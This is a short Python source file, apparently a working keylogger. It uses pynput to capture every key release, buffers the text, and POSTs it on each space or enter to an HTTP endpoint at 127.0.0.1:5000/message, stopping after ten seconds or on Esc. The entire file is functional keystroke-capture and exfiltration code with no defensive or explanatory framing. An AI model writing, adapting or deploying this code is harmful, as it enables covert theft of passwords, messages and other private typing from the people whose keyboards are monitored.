from typing import List
from pynput.keyboard import Key, Listener 
import requests

char_count = 0
saved_keys = []

def on_key_press(key: str):
   try:
       print("Key Pressed: ", key)
   except Exception as ex:
       print("There was an error: ", ex)

def on_key_release(key):
   global saved_keys, char_count

   if key == Key.esc:
       return False
   else:
       if key == Key.enter:
           write_to_file(saved_keys)
           char_count = 0
           saved_keys = []

       elif key == Key.space:
           key = " "

           write_to_file(saved_keys)
           saved_keys = []
           char_count = 0

       saved_keys.append(key)
       char_count += 1

def write_to_file(keys: List[str]):
    output = ""
    for key in keys:
       key = str(key).replace("'", "")
   
       if "key".upper() not in key.upper():
           output += key
    r = requests.post("http://127.0.0.1:5000/message", data=output)
    print(r.status_code, r.json())

with Listener(on_press=on_key_press, on_release=on_key_release) as listener:
   print("Start key logging...")
   listener.join(timeout=10)
   print("End key logging...")

